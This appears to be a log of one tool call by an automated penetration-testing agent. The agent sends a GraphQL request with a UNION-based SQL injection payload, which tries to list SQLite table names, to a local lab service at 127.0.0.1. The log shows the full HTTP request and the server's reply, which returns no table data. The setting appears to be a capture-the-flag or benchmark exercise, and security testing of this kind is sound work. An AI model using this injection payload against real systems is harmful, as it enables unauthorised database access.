# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_extract_table_names
- **Call ID**: 3IiZygAH3KbmV3ZTxpgrQsXMHzk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,(SELECT group_concat(name) FROM sqlite_master WHERE type=''table''),4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (374 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 142

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1,2,(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 170ns, connect: 205.502µs, server: 4.913559ms, total: 5.726185ms
[info] response: HTTP/1.1 200 OK (body size: 47)
[info] response packet [size:172] saved to /home/djx/yakit-projects/temp/http-response-4182382986.txt
[info] response packet (172 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:00:05 GMT
server: uvicorn
content-type: application/json
Content-Length: 47

{"data": {"jobs": [{"id": 1, "type": "jobs"}]}}
``````````

## STDERR

(empty)
